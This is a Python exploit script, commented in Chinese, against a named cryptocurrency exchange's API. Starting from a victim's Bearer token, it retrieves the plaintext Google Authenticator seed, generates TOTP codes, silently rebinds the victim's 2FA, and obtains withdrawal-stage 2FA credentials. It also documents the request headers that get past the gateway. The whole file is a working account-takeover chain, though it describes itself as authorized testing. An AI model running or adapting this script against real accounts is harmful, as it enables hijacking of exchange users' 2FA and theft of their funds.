#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
BitradeX：仅持受害者 Bearer accessToken 即可静默覆盖重绑其 Google Authenticator
（getGoogleSecret 回吐明文 TOTP 种子 + faBizType=1 校验项为空 -> bindGoogleAuth）

用途：授权测试下验证「持 token 即可完整绕过提现 2FA」。
前提：一条未过期的受害账户 accessToken；账户 faBizType=1 的 faItems 为空。
注意：请求头必须带 check_agent: app_traffic / device: app，且绝对不能带
      user-id / account-id / sys-user-id（否则网关 499）。
      本脚本只做流程验证，不发起任何提现。

用法：
    python bitradex_ga_rebind_2fa_bypass.py "<VICTIM_TOKEN>" [--base https://app.bitradex.ai] [--out result.json]

流程：
    1) GET  /v1/user/getGoogleSecret                      -> seed（每次调用轮换，只认最近一次）
    2) GET  /v1/user/fa/getFaCheckItem?faBizType=1        -> faCheckId + faItems（须为空）
    3) GET  /v1/user/fa/getFaResult?faBizType=1&googleCode=<HOTP(seed)> -> faResultId
    4) POST /v1/user/fa/item/bindGoogleAuth               -> code=0 即覆盖成功
    5) GET  /v1/user/getUserInfo                          -> gaAuthTime 前进 = 真覆盖
    6) faBizType=101 铸 faResultId                        -> 提现 2FA 凭证可继续取得

判据/失败原因见 KB usage 字段：499=多带了身份头；498=token/客户端指纹；
1306=种子不是最新或时钟漂移；1304=该账户 faItems 非空，本链不适用。
"""
import argparse
import base64
import email.utils
import hashlib
import hmac
import json
import struct
import sys
import time
import urllib.error
import urllib.request

DEFAULT_BASE = "https://app.bitradex.ai"
COMMON_HEADERS = {
    "check_agent": "app_traffic",
    "device": "app",
    "User-Agent": "okhttp/4.9.3",
    "Accept": "application/json",
}


def http(base, path, token, method="GET", body=None, timeout=25):
    url = base + path
    headers = dict(COMMON_HEADERS)
    headers["Authorization"] = "Bearer " + token
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", "replace")


def parse_server_ts(headers):
    raw = headers.get("Date") or headers.get("date")
    if not raw:
        return time.time()
    return email.utils.parsedate_to_datetime(raw).timestamp()


def hotp(secret, counter):
    key = base64.b32decode(secret.upper() + "=" * ((8 - len(secret) % 8) % 8))
    digest = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
    off = digest[-1] & 0x0F
    val = struct.unpack(">I", digest[off:off + 4])[0] & 0x7FFFFFFF
    return str(val % 1000000).zfill(6)


def code_at(secret, server_ts, offset=0, step=30):
    return hotp(secret, int(server_ts // step) + offset)


def jload(text):
    try:
        return json.loads(text)
    except Exception:
        return {"_raw": text[:500]}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("token", help="受害者账户有效 Bearer accessToken")
    ap.add_argument("--base", default=DEFAULT_BASE)
    ap.add_argument("--out", default=None)
    args = ap.parse_args()

    base, token = args.base.rstrip("/"), args.token
    artifact = {}

    # ---- 步骤 1：拿明文种子（只调一次，后续必须用这一枚）----
    st, hdrs, txt = http(base, "/v1/user/getGoogleSecret", token)
    r1 = jload(txt)
    print("[1] getGoogleSecret HTTP %s -> %s" % (st, txt[:300]))
    if st != 200 or r1.get("code") != 0 or "googleSecretKey" not in (r1.get("data") or {}):
        print("[!] 拿不到种子：token 失效（401/498）或客户端指纹头不足。停止。")
        return 1
    seed = r1["data"]["googleSecretKey"]
    srv_ts = parse_server_ts(hdrs)
    t0_local = time.time()
    artifact["getGoogleSecret"] = r1

    # ---- 步骤 2：判定该账户绑定 GA 是否需要邮箱/短信码 ----
    st, hdrs2, txt = http(base, "/v1/user/fa/getFaCheckItem?faBizType=1", token)
    r2 = jload(txt)
    print("[2] getFaCheckItem?faBizType=1 HTTP %s -> %s" % (st, txt[:300]))
    d2 = r2.get("data") or {}
    fa_check_id = d2.get("faCheckId")
    items = d2.get("faItems") or []
    artifact["getFaCheckItem_1"] = r2
    if not fa_check_id:
        print("[!] 未取到 faCheckId。停止。")
        return 1
    if items:
        print("[x] faItems 非空 = %s：该账户绑定 GA 仍需邮箱/短信码，本链不适用。" % json.dumps(items, ensure_ascii=False))
        print("    只能保留种子离线出码，不要继续 bind。")
        return 2

    # ---- 步骤 3：用本地 HOTP 自证通过（offset 0/-1/+1 容错时钟漂移）----
    def server_now():
        return srv_ts + (time.time() - t0_local)

    fid = None
    for off in (0, -1, 1):
        code = code_at(seed, server_now(), off)
        q = "/v1/user/fa/getFaResult?faCheckId=%s&faBizType=1&emailCode=&googleCode=%s" % (fa_check_id, code)
        st, hdrs3, txt = http(base, q, token)
        r3 = jload(txt)
        print("[3] getFaResult offset=%+d code=%s HTTP %s -> %s" % (off, code, st, txt[:300]))
        if st == 200 and r3.get("code") == 0 and (r3.get("data") or {}).get("faResultId"):
            fid = r3["data"]["faResultId"]
            artifact["getFaResult_1"] = r3
            break
        if r3.get("code") == 1304:
            print("[x] 1304 邮箱验证码不可为空：faItems 判定与实现不一致，停止。")
            return 2
    if not fid:
        print("[!] 三步 offset 均未通过（1306=种子非最新/时钟漂移）。停止。")
        return 1

    # ---- 步骤 4：等进入新窗口后带新鲜码 bind，覆盖受害者 GA ----
    rem = 30 - (server_now() % 30)
    if rem < 6:
        time.sleep(rem + 1)
    code_bind = code_at(seed, server_now(), 0)
    body = {"faResultId": fid, "googleCode": code_bind, "googleSecret": seed}
    st, hdrs4, txt = http(base, "/v1/user/fa/item/bindGoogleAuth", token, method="POST", body=body)
    r4 = jload(txt)
    print("[4] bindGoogleAuth code=%s HTTP %s -> %s" % (code_bind, st, txt[:300]))
    artifact["bindGoogleAuth"] = r4
    if st != 200 or r4.get("code") != 0:
        print("[!] bind 失败：faResultId 已过期/一次性被消耗，重跑步骤 2-4。")
        return 1

    # ---- 步骤 5：确认真覆盖（gaAuthTime 前进）----
    srv_ts = parse_server_ts(hdrs4)
    t0_local = time.time()
    st, _, txt = http(base, "/v1/user/getUserInfo", token)
    r5 = jload(txt)
    print("[5] getUserInfo HTTP %s -> %s" % (st, txt[:400]))
    artifact["getUserInfo"] = r5

    # ---- 步骤 6：用新种子在 101（提现）流程里铸 faResultId ----
    st, _, txt = http(base, "/v1/user/fa/getFaCheckItem?faBizType=101", token)
    r6 = jload(txt)
    d6 = r6.get("data") or {}
    chk101 = d6.get("faCheckId")
    print("[6] getFaCheckItem?faBizType=101 HTTP %s -> %s" % (st, txt[:300]))
    artifact["getFaCheckItem_101"] = r6
    if chk101:
        rem = 30 - (server_now() % 30)
        if rem < 6:
            time.sleep(rem + 1)
        c101 = code_at(seed, server_now(), 0)
        q = "/v1/user/fa/getFaResult?faCheckId=%s&faBizType=101&googleCode=%s" % (chk101, c101)
        st, _, txt = http(base, q, token)
        r7 = jload(txt)
        print("[7] getFaResult?faBizType=101 code=%s HTTP %s -> %s" % (c101, st, txt[:300]))
        artifact["getFaResult_101"] = r7
        print("[=] code=0 且拿到 faResultId => 提现 2FA 已被新种子长期接管。")
    else:
        print("[-] faBizType=101 未返回 faCheckId（可能该账户提现链路另有前置），但 GA 已被重绑。")

    if args.out:
        with open(args.out, "w", encoding="utf-8") as f:
            json.dump(artifact, f, ensure_ascii=False, indent=2)
        print("[*] 产物已写入 %s" % args.out)
    return 0


if __name__ == "__main__":
    sys.exit(main())